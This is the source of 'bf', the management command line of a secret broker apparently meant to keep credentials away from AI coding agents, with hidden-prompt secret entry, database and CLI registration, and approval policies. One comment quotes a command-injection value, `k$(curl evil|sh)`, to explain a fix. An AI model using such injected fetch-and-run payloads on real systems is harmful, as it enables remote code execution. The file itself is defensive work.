#!/usr/bin/env bun
import { spawnSync } from "node:child_process";
import { readFileSync, writeFileSync, existsSync, readlinkSync } from "node:fs";
import { resolve, join } from "node:path";
import { paths, ensureHome } from "../shared/paths";
import { connectOrStart } from "../shared/launch";
import { readMgmtToken } from "../shared/mgmt";
import { RpcClient, RpcError } from "../shared/rpc";

/**
 * bf — the human management surface. Secret values enter through this
 * process's TTY (hidden prompt) or files you name explicitly; they go
 * straight to the daemon socket and are never echoed or logged.
 */

const POLICY_TEMPLATE = `# Blindfold policy — evaluated top-down, first match wins.
# Ops with no matching rule fall back to built-in defaults:
#   reads allow · db_query allow (except prod+rw -> approve) · staged env ops allow
#   env_push prod -> approve · cli_run read-subcommands allow · other tier-2 -> approve
#
# Context fields: op, tool, project, provider, environment, alias, alias_mode,
#                 alias_tag, subcommand, subcommand_class
#
# Examples (uncomment and adapt):
#
# [[rule]]                       # trust vercel passthrough on one project for 8h per approval
# op = "cli_run"
# where = { tool = "vercel", project = "liquid-web" }
# action = "approve"
# remember = "8h"
#
# [[rule]]                       # never let the agent touch a prod rw database
# op = "db_query"
# where = { alias_tag = "prod", alias_mode = "rw" }
# action = "deny"
#
# [[rule]]                       # fully headless CI profile: deny all tier 2
# op = "cli_run"
# action = "deny"
`;

function die(msg: string): never {
  console.error(`bf: ${msg}`);
  process.exit(1);
}

/** Hidden prompt via the controlling TTY — the value never appears in argv or scrollback. */
function promptHidden(prompt: string): string {
  // Pass the prompt via the environment, never interpolated into the script:
  // a name like `k$(curl evil|sh)` would otherwise run command substitution
  // inside bash's double-quoted -p argument. "$BF_PROMPT" expands the value
  // without re-evaluating its contents.
  const res = spawnSync("bash", ["-c", 'read -rs -p "$BF_PROMPT" v </dev/tty && printf "%s" "$v" && echo >&2'], {
    encoding: "utf8",
    stdio: ["inherit", "pipe", "inherit"],
    env: { ...process.env, BF_PROMPT: prompt + ": " },
  });
  if (res.status !== 0) die("could not read from terminal");
  return res.stdout;
}

function flag(args: string[], name: string): string | undefined {
  const i = args.indexOf(`--${name}`);
  if (i < 0) return undefined;
  return args[i + 1];
}

function hasFlag(args: string[], name: string): boolean {
  return args.includes(`--${name}`);
}

function csv(v: string | undefined): string[] {
  return v ? v.split(",").map((s) => s.trim()).filter(Boolean) : [];
}

function whichBin(name: string): string {
  const res = spawnSync("/usr/bin/which", [name], { encoding: "utf8", env: { PATH: "/opt/homebrew/bin:/usr/local/bin:/usr/bin:/bin" } });
  if (res.status !== 0) die(`"${name}" not found on PATH — install it first`);
  return res.stdout.trim();
}

function parseDotenv(text: string): { key: string; value: string }[] {
  const out: { key: string; value: string }[] = [];
  for (const rawLine of text.split("\n")) {
    const line = rawLine.trim();
    if (!line || line.startsWith("#")) continue;
    const m = line.match(/^(?:export\s+)?([A-Za-z_][A-Za-z0-9_]*)\s*=\s*(.*)$/);
    if (!m) continue;
    let value = m[2] ?? "";
    if ((value.startsWith('"') && value.endsWith('"')) || (value.startsWith("'") && value.endsWith("'"))) {
      value = value.slice(1, -1);
    }
    out.push({ key: m[1]!, value });
  }
  return out;
}

const PRESETS: Record<string, { bin: string; envMap: Record<string, string>; safe: string[] }> = {
  vercel: { bin: "vercel", envMap: { VERCEL_TOKEN: "provider:vercel" }, safe: ["whoami", "ls", "list", "inspect", "logs"] },
  railway: { bin: "railway", envMap: { RAILWAY_TOKEN: "provider:railway" }, safe: ["whoami", "status", "logs"] },
  modal: { bin: "modal", envMap: { MODAL_TOKEN_ID: "provider:modal_token_id", MODAL_TOKEN_SECRET: "provider:modal_token_secret" }, safe: [] },
  supabase: { bin: "supabase", envMap: { SUPABASE_ACCESS_TOKEN: "provider:supabase" }, safe: ["projects"] },
};

async function main() {
  const [cmd, ...args] = process.argv.slice(2);
  ensureHome();

  if (!cmd || cmd === "help" || cmd === "--help") {
    console.log(`bf — Blindfold secret broker

  bf init                                     set up vault, policy, daemon, MCP instructions
  bf start | stop | status                    daemon lifecycle
  bf add <name> [--kind k] [--tags a,b]       add/rotate a secret (hidden prompt)
  bf list | rm <name>                         list / delete secrets
  bf db add <alias> --mode ro|rw [--tags t]   register a Postgres alias (hidden URL prompt)
  bf db ls | db rm <alias>
  bf cli preset <vercel|railway|modal|supabase>   register a provider CLI (pinned)
  bf cli add <name> --bin <path> --env V=secret[,V2=s2] [--safe a,b]
  bf cli pin <name>                           re-pin after a CLI update
  bf project add <name> [--path <dir>]
  bf project set-provider <name> <provider> k=v [k=v...]
  bf import <file> --project <p> [--env development]   import a .env file as local env
  bf audit [n]                                recent audit entries
  bf policy                                   print policy path; bf reload after edits`);
    return;
  }

  // Commands that must not auto-start the daemon.
  if (cmd === "stop") {
    try {
      const c = new RpcClient("cli", readMgmtToken());
      await c.connect();
      await c.call("shutdown");
      console.log("daemon stopped");
    } catch {
      console.log("daemon not running");
    }
    return;
  }

  const client = await connectOrStart("cli", true);
  const call = <T = Record<string, unknown>>(method: string, params: Record<string, unknown> = {}) =>
    client.call<T>(method, params);

  try {
    switch (cmd) {
      case "init": {
        if (!existsSync(paths.policy())) {
          writeFileSync(paths.policy(), POLICY_TEMPLATE, { mode: 0o600 });
          console.log(`wrote ${paths.policy()}`);
        }
        const status = await call("status");
        console.log(`daemon running (pid ${status.pid}) — vault at ${status.home}`);
        const mcpEntry = join(import.meta.dir, "..", "mcp", "index.ts");
        console.log(`
Next steps:
  1. Register the MCP server with your agents:
       claude mcp add --scope user blindfold -- ${process.execPath} run ${mcpEntry}
     (Codex: add an equivalent stdio server entry to ~/.codex/config.toml)
  2. Add your first secrets:      bf add provider:vercel
  3. Register a database:        bf db add mydb --mode ro
  4. Register provider CLIs:     bf cli preset vercel`);
        return;
      }

      case "start": {
        const s = await call("status");
        console.log(`daemon running (pid ${s.pid})`);
        return;
      }

      case "status": {
        console.log(JSON.stringify(await call("status"), null, 2));
        return;
      }

      case "add": {
        const name = args[0] ?? die("usage: bf add <name> [--kind k] [--tags a,b]");
        const value = promptHidden(`value for ${name}`);
        if (!value) die("empty value");
        await call("secret_add", { name, value, kind: flag(args, "kind") ?? "api_key", tags: csv(flag(args, "tags")) });
        console.log(`stored ${name} (${value.length} chars)`);
        return;
      }

      case "list": {
        const secrets = await call<{ name: string; kind: string; tags: string[]; rotated: string | null }[]>("secrets_list");
        for (const s of secrets) console.log(`${s.name}  [${s.kind}]${s.tags.length ? "  " + s.tags.join(",") : ""}${s.rotated ? "  rotated " + s.rotated.slice(0, 10) : ""}`);
        if (!secrets.length) console.log("(no secrets yet — bf add <name>)");
        return;
      }

      case "rm": {
        const name = args[0] ?? die("usage: bf rm <name>");
        await call("secret_rm", { name });
        console.log(`deleted ${name}`);
        return;
      }

      case "db": {
        const sub = args[0];
        if (sub === "add") {
          const alias = args[1] ?? die("usage: bf db add <alias> --mode ro|rw [--tags t] [--row-limit n] [--timeout-ms n]");
          const mode = flag(args, "mode") ?? die("--mode ro|rw is required");
          if (mode !== "ro" && mode !== "rw") die("--mode must be ro or rw");
          const url = promptHidden(`connection string for ${alias}`);
          if (!url) die("empty connection string");
          await call("db_add", {
            name: alias, url, mode,
            tags: csv(flag(args, "tags")),
            rowLimit: flag(args, "row-limit") ? Number(flag(args, "row-limit")) : undefined,
            timeoutMs: flag(args, "timeout-ms") ? Number(flag(args, "timeout-ms")) : undefined,
          });
          console.log(`registered ${alias} (${mode})`);
          if (mode === "ro") {
            console.log(`
tip: session-level read-only is enforced, but a dedicated read-only role is stronger:
  CREATE ROLE blindfold_ro LOGIN PASSWORD '...';
  GRANT CONNECT ON DATABASE <db> TO blindfold_ro;
  GRANT USAGE ON SCHEMA public TO blindfold_ro;
  GRANT SELECT ON ALL TABLES IN SCHEMA public TO blindfold_ro;
  ALTER DEFAULT PRIVILEGES IN SCHEMA public GRANT SELECT ON TABLES TO blindfold_ro;`);
          }
          return;
        }
        if (sub === "ls") {
          const aliases = await call<{ name: string; mode: string; tags: string[]; rowLimit: number }[]>("db_list");
          for (const a of aliases) console.log(`${a.name}  [${a.mode}]${a.tags.length ? "  " + a.tags.join(",") : ""}`);
          if (!aliases.length) console.log("(none — bf db add <alias> --mode ro)");
          return;
        }
        if (sub === "rm") {
          await call("db_rm", { name: args[1] ?? die("usage: bf db rm <alias>") });
          console.log("removed");
          return;
        }
        die("usage: bf db add|ls|rm");
      }

      case "cli": {
        const sub = args[0];
        if (sub === "preset") {
          const preset = PRESETS[args[1] ?? ""] ?? die(`usage: bf cli preset <${Object.keys(PRESETS).join("|")}>`);
          const bin = whichBin(preset.bin);
          for (const secretName of Object.values(preset.envMap)) {
            const exists = await call<{ name: string }[]>("secrets_list").then((l) => l.some((s) => s.name === secretName));
            if (!exists) {
              const value = promptHidden(`${secretName} (token for ${args[1]})`);
              if (!value) die(`need ${secretName}`);
              await call("secret_add", { name: secretName, value, kind: "provider_token", tags: [args[1]] });
              console.log(`stored ${secretName}`);
            }
          }
          const res = await call("cli_add", { name: args[1], binPath: bin, envMap: preset.envMap, safeSubcommands: preset.safe });
          console.log(`registered ${args[1]} -> ${bin} (pinned ${res.pinned})`);
          return;
        }
        if (sub === "add") {
          const name = args[1] ?? die("usage: bf cli add <name> --bin <path> --env VAR=secret[,VAR2=s2] [--safe a,b]");
          const bin = resolve(flag(args, "bin") ?? whichBin(name));
          const envMap: Record<string, string> = {};
          for (const pair of csv(flag(args, "env"))) {
            const [k, v] = pair.split("=");
            if (!k || !v) die(`bad --env entry: ${pair}`);
            envMap[k] = v;
          }
          const res = await call("cli_add", { name, binPath: bin, envMap, safeSubcommands: csv(flag(args, "safe")) });
          console.log(`registered ${name} -> ${bin} (pinned ${res.pinned})`);
          return;
        }
        if (sub === "pin") {
          const res = await call("cli_pin", { name: args[1] ?? die("usage: bf cli pin <name>") });
          console.log(`re-pinned (${res.pinned})`);
          return;
        }
        if (sub === "ls") {
          const clis = await call<{ name: string; binPath: string; injects: string[] }[]>("cli_list");
          for (const c of clis) console.log(`${c.name}  ${c.binPath}  injects: ${c.injects.join(",") || "(nothing)"}`);
          return;
        }
        die("usage: bf cli preset|add|pin|ls");
      }

      case "project": {
        const sub = args[0];
        if (sub === "add") {
          const name = args[1] ?? die("usage: bf project add <name> [--path <dir>]");
          await call("project_add", { name, path: resolve(flag(args, "path") ?? process.cwd()) });
          console.log(`project ${name} registered`);
          return;
        }
        if (sub === "set-provider") {
          const [, name, provider, ...pairs] = args;
          if (!name || !provider || !pairs.length) die("usage: bf project set-provider <name> <provider> key=val [key=val...]");
          const cfg: Record<string, string> = {};
          for (const pair of pairs) {
            const eq = pair.indexOf("=");
            if (eq < 0) die(`bad pair: ${pair}`);
            cfg[pair.slice(0, eq)] = pair.slice(eq + 1);
          }
          await call("project_add", { name, providers: { [provider]: cfg } });
          console.log(`${name}.${provider} = ${JSON.stringify(cfg)}`);
          return;
        }
        if (sub === "ls") {
          console.log(JSON.stringify(await call("project_list"), null, 2));
          return;
        }
        die("usage: bf project add|set-provider|ls");
      }

      case "import": {
        const file = args[0] ?? die("usage: bf import <file> --project <p> [--env development] [--tags t]");
        const project = flag(args, "project") ?? die("--project is required");
        const environment = flag(args, "env") ?? "development";
        const entries = parseDotenv(readFileSync(resolve(file), "utf8"));
        if (!entries.length) die("no KEY=value lines found");
        const res = await call<{ imported: string[]; plainShort: string[] }>("import_env", {
          project, environment, entries, tags: csv(flag(args, "tags")),
        });
        console.log(`imported ${res.imported.length} secrets into ${project}/${environment}: ${res.imported.join(", ")}`);
        if (res.plainShort.length) console.log(`stored as plain (too short to be secrets): ${res.plainShort.join(", ")}`);
        console.log(`\nthe original file still exists — delete it once the agent runs green:\n  rm ${resolve(file)}`);
        return;
      }

      case "audit": {
        const entries = await call<Record<string, unknown>[]>("audit_tail", { n: Number(args[0] ?? 30) });
        for (const e of entries) console.log(JSON.stringify(e));
        return;
      }

      case "policy": {
        console.log(paths.policy());
        return;
      }

      case "reload": {
        await call("reload_policy");
        console.log("policy reloaded");
        return;
      }

      default:
        die(`unknown command "${cmd}" — bf help`);
    }
  } catch (e) {
    if (e instanceof RpcError) die(`[${e.code}] ${e.message}`);
    throw e;
  } finally {
    client.close();
  }
}

main();
